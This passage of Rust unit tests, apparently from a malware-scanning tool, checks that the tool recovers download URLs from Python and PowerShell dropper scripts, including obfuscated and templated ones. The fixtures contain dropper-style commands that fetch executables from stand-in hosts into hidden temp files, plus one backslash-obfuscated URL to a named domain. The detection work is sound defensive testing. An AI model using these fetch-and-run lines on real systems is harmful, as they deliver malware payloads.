requests.get("http://%s/pct.%s" % (host, "ppc"))
requests.get("http://" + host + "/concat.bin")
"#;
        let discovery = references_in_bytes(script, "dropper.py");
        let urls = locators(&discovery.references);
        for expected in [
            "http://198.51.100.10:8080/bot.x86_64",
            "http://198.51.100.10:8080/bot.arm64",
            "http://198.51.100.10/fmt.mips",
            "http://198.51.100.10/pct.ppc",
            "http://198.51.100.10/concat.bin",
        ] {
            assert!(
                urls.contains(&expected),
                "missing expanded Python URL {expected}; got {urls:?}"
            );
        }
    }

    #[test]
    fn powershell_expands_foreach_cmdlet_webclient_concat_and_format_urls() {
        let script = br#"$HostIp = "198.51.100.20"
$Port = 8443
foreach ($a in @("x64", "arm64")) {
    iwr "http://$hostip:$port/stage.$a.exe" -OutFile "$env:TEMP\.s.exe"
}
$url = "http://" + $HostIp + "/concat.ps1"
irm $url
$fmt = "http://{0}/fmt.{1}" -f $HostIp, "bin"
(New-Object Net.WebClient).DownloadFile($fmt, "$env:TEMP\.f.exe")
"#;
        let discovery = references_in_bytes(script, "dropper.ps1");
        let urls = locators(&discovery.references);
        for expected in [
            "http://198.51.100.20:8443/stage.x64.exe",
            "http://198.51.100.20:8443/stage.arm64.exe",
            "http://198.51.100.20/concat.ps1",
            "http://198.51.100.20/fmt.bin",
        ] {
            assert!(
                urls.contains(&expected),
                "missing expanded PowerShell URL {expected}; got {urls:?}"
            );
        }
    }

    #[test]
    fn powershell_verbatim_single_quoted_strings_do_not_expand() {
        let script = br#"$h = "198.51.100.30"
iwr 'http://$h/literal.exe' -OutFile a.exe
"#;
        let discovery = references_in_bytes(script, "literal.ps1");
        let urls = locators(&discovery.references);
        assert!(
            !urls.iter().any(|u| u.contains("198.51.100.30")),
            "single-quoted PS string must not expand: {urls:?}"
        );
    }

    #[test]
    fn python_and_powershell_expansion_is_bounded_on_large_products() {
        let py = br#"import urllib.request
for a in ["1", "2", "3", "4", "5", "6", "7", "8"]:
    for b in ["a", "b", "c", "d", "e", "f", "g", "h"]:
        urllib.request.urlretrieve(f"http://198.51.100.40/{a}.{b}", "/tmp/.x")
"#;
        let py_disc = references_in_bytes(py, "bounded.py");
        let py_expanded: Vec<_> = py_disc
            .references
            .iter()
            .filter(|r| {
                r.source == super::super::tag::AST_FETCH_CALL
                    && matches!(&r.locator, filefacts::RefLocator::Url(u) if u.starts_with("http://198.51.100.40/") && !u.contains('{'))
            })
            .collect();
        assert!(!py_expanded.is_empty());
        assert!(
            py_expanded.len() <= super::MAX_EXPANSIONS_PER_EXPR,
            "Python expansion must stay bounded; got {}",
            py_expanded.len()
        );

        let ps = br#"foreach ($a in @("1","2","3","4","5","6","7","8")) {
    foreach ($b in @("a","b","c","d","e","f","g","h")) {
        iwr "http://198.51.100.41/$a.$b" -OutFile x.bin
    }
}
"#;
        let ps_disc = references_in_bytes(ps, "bounded.ps1");
        let ps_expanded: Vec<_> = ps_disc
            .references
            .iter()
            .filter(|r| {
                r.source == super::super::tag::AST_FETCH_CALL
                    && matches!(&r.locator, filefacts::RefLocator::Url(u) if u.starts_with("http://198.51.100.41/") && !u.contains('$'))
            })
            .collect();
        assert!(!ps_expanded.is_empty());
        assert!(
            ps_expanded.len() <= super::MAX_EXPANSIONS_PER_EXPR,
            "PowerShell expansion must stay bounded; got {}",
            ps_expanded.len()
        );
    }

    #[test]
    fn python_deobfuscates_backslash_url_in_urllib2_urlopen() {
        let script = br#"import urllib2
print urllib2.urlopen('http://ki\s\s.a-d\og.t\o\p/t.sh').read()
"#;
        let discovery = references_in_bytes(script, "drop.py");
        let urls = locators(&discovery.references);
        assert!(
            urls.contains(&"http://kiss.a-dog.top/t.sh"),
            "missing deobfuscated Python URL; got {urls:?}"
        );
    }

    #[test]
    fn a_method_named_beside_its_arguments_is_still_a_download() {
        for call in [
            "$wc.DownloadString.Invoke(\"http://$h/a\")",
            "$wc.DownloadString(\"http://$h/a\").Trim()",
        ] {
            let script = format!("$h = '198.51.100.7'\n{call}\n");
            let found = references_in_bytes(script.as_bytes(), "a.ps1");
            assert!(
                locators(&found.references).contains(&"http://198.51.100.7/a"),
                "{call}"
            );
        }
    }

    #[test]
    fn a_template_of_endless_parts_is_not_expanded() {
        let script = format!(
            "import requests\nh = 'a'\nrequests.get(f\"http://b.test/{}\")\n",
            "{h}".repeat(100)
        );
        let found = references_in_bytes(script.as_bytes(), "a.py");
        assert!(
            !locators(&found.references)
                .iter()
                .any(|url| url.contains("aaaa"))
        );
    }
}
